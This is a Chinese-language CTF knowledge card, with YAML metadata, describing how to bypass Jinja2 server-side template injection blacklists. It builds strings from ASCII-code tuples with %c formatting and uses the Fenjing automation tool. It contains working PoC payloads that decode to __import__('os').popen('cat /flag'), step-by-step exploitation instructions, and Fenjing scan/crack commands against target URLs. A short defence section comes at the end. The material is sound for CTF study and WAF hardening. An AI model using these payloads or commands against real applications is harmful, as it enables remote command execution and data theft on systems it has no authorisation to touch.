---
id: web-python-ssti-jinja2-percent-c-char-blacklist-bypass
title: Jinja2 SSTI 字符黑名单绕过：用 %c 格式化元组构造任意字符串（焚靖自动化）
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-percent-c-string-construction-blacklist-bypass
aliases:
- Jinja2 %c 构造字符串
- SSTI 无引号无下划线绕过
- 焚靖 Fenjing
- lipsum urlencode first 取百分号
- dict(c=x)|join 取字符
- 变量名算术绕过数字黑名单
tags:
- python
- jinja2
- ssti
- waf-bypass
- blacklist
- percent-c
- fenjing
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-13'
updated: '2026-11-14'
verification:
  verified_by: verifier-V713
  verified_at: '2026-11-14T00:33:43+08:00'
  notes: 原文无图片（img 为空目录）。已逐段核对：ez_ze WAF 正则与 (('%c'*35)%(...)) payload 解码后确为 __import__('os').popen('cat /flag')（35 个 ASCII 码逐位吻合）；SSTI-Lab Level 13 黑名单与该 payload 一致，((lipsum()|urlencode|first)~(dict(c=x)|join))*29 中 lipsum() 默认 HTML 输出首字符 '<' 经 urlencode 变 %3C，故 first 得 '%'，与原文结果自洽；Level 9 的 zb+e=29、llla+t=118 及 CTFShow web372/web369 的 (lla+lla+lla)=33 等表达式均在原文；用户反馈黑名单 36 次重复 payload 亦与原文逐字一致。原文本质是焚靖工具介绍，仅有工具 INFO 日志与模拟终端交互，无目标端回显/flag 截图，卡内 confidence=medium 与'未验证点'如实；payload 语法与字符串映射已静态验证，但未对目标复现。affected_versions 无（工具型文章，原文无组件版本）。
---

## 一句话结论

当 Jinja2 SSTI 的 WAF 同时黑名单掉引号、下划线、点、方括号、数字甚至 `os`/`popen` 等关键字时，可以在模板表达式里用 Python 风格的 `%c` 格式化构造任意字符串——`('%c'*N) % (ascii码元组)` 生成如 `__import__('os').popen('cat /flag')` 的目标串；`%c` 本身、数字与运算符再用 `lipsum|urlencode|first`、`dict(c=x)|join`、模板变量名算术（如 `zb+e`）等表达式拼出，从而在不出现任何被禁字面量的情况下执行命令。焚靖（Fenjing）把这类等价表达式的搜索与组合自动化，支持 scan/crack/webui 与库调用。

## 原理

- **`%c` 是 Python 字符串格式化**：`'%c' % 95` 得到 `_`，多个 `%c` 与元组相乘即 `('%c'*35) % (95,95,...)` 逐字符拼出任意 ASCII 字符串；目标串完全由整数元组表示，不含被黑名单检测的 `_`、字母关键字、引号等。
- **`%c` 自身也要绕过**：若 `'`/`"` 被禁，可用 Jinja 过滤器从现有字符串取字符，例如 `lipsum|urlencode|first` 取 URL 编码输出的首字符 `%`，`dict(c=x)|join` 迭代字典键得到 `c`，两者用 `~` 连接成 `%c`；重复 N 次得到格式化模板。
- **数字也要绕过**：当阿拉伯数字被过滤，可用模板里现成的变量名做算术（原文 Level 9 用 `zb+e`、`llla+t` 等拼出 29/118 等数字），作为 `%c` 重复次数和 ASCII 码元组元素；也可用 `lipsum|string|list|batch(n)|first|last` 从固定字符串取字符/数字。
- **点号/属性访问也要绕过**：用 `|attr('...')` 过滤器替代 `.`，字符串键用相邻字面量或拼接收敛；`{{ }}` 被禁时用 `{%print ...%}` 语句块输出。
- **为什么能自动搜索**：CTF WAF 多是对 payload 做正则/字符串匹配的幂等函数（匹配到危险内容就拒绝），等价表达式空间足够大；工具把“生成字符/数字/字符串/属性访问”做成可组合的 AST 片段，按 WAF oracle（回显、布尔、时延）搜索可通过的组合。
- **组合实例**：原文在黑名单 `_ . [ ] ' " 数字 args os {{ request` 下生成 `((((lipsum()|urlencode|first)+(dict(c=x)|join))*(lla+lla+lla))%((sbb+...),...))`，即用表达式拼出 `%c%c...` 模板与 ASCII 码元组，最终还原 `__import__('os').popen('sleep 5')`。

## 触发条件

- 用户输入被拼进 Jinja2 模板源码并渲染（SSTI）。
- WAF/黑名单基于正则或字符串匹配，且存在未被过滤的字符/过滤器/变量可用于构造表达式（如 `lipsum`、`dict`、`urlencode`、`attr`、`print` 标签）。
- 有回显、布尔差异或时延等 oracle 可判断 payload 是否执行。

## 利用步骤

1. 探测过滤：确定被禁字符/关键字（引号、下划线、点、方括号、数字、`os`、`popen`、`{{` 等）与可用过滤器。
2. 构造字符生成器：用 `lipsum|urlencode|first` 得 `%`、`dict(c=x)|join` 得 `c`，拼出 `%c`；用变量名算术或 batch 取字符生成数字。
3. 用 `('%c'*N)%(码元组)` 构造目标命令字符串（如 `__import__('os').popen('cat /flag')`），再用 `|attr`/`__getitem__` 等无点号方式调用。
4. 通过 `{%print ...%}` 或回显点输出结果；无回显时用 `sleep`/时间盲注或写文件外带。
5. 用焚靖自动化：`python -m fenjing scan --url <target>` 自动发现表单并攻击；无表单时 `python -m fenjing crack --url <target> --method GET --inputs name`；或 `pip install fenjing` 后 `from fenjing import exec_cmd_payload`，传入自定义 WAF 函数让其搜索可通过的 payload。

## PoC

```jinja2
{# 无字符黑名单时：直接构造 __import__('os').popen('cat /flag') #}
{{ ('%c'*35)%(95,95,105,109,112,111,114,116,95,95,40,39,111,115,39,41,46,112,111,112,101,110,40,39,99,97,116,32,47,102,108,97,103,39,41) }}

{# 引号/下划线被禁时：用 lipsum|urlencode|first 取 %、dict(c=x)|join 取 c，拼出 %c 模板并重复 #}
{{ ((((lipsum()|urlencode|first)~(dict(c=x)|join))*29)%(95,95,105,109,112,111,114,116,95,95,40,39,111,115,39,41,46,112,111,112,101,110,40,39,101,110,118,39,41)) }}
```

```bash
# 焚靖自动化
pip install fenjing
python -m fenjing scan --url 'http://target/'
python -m fenjing crack --url 'http://target/' --method GET --inputs name
```

## 变体与关联

- 无引号时可用 `chr`/`__builtins__['chr']` 逐字符构造关键字（参见 `web-python-ssti-jinja2-flag-keyword-chr-subclass-index-bypass`）；无点号时用 `|attr` 或 `__getitem__`（参见 `web-python-ssti-jinja2-cycler-getitem-adjacent-literal-fenjing`）。
- `dict|join` 拼关键字、`lipsum` 切分取字符也是常用字符来源（参见 `web-python-ssti-jinja2-dict-join-keyword-construction`）。
- 无回显时结合 sleep/时间盲注与数字生成技巧（参见 `web-python-ssti-jinja2-popen-bash-sleep-time-blind-digit-bypass`）。

## 检测与防御

- 不要把用户输入当模板源码；使用固定模板 + 参数渲染，或启用 Jinja2 SandboxedEnvironment 白名单。
- WAF 不要只做正则黑名单：对 `%c` 重复、`%(` 元组格式化、`lipsum|urlencode|first`、变量名长串算术等组合特征做语法级检测；限制模板表达式长度与可用过滤器。
- 输出编码与最小权限运行；监测异常 `sleep`/外连/文件写入行为。
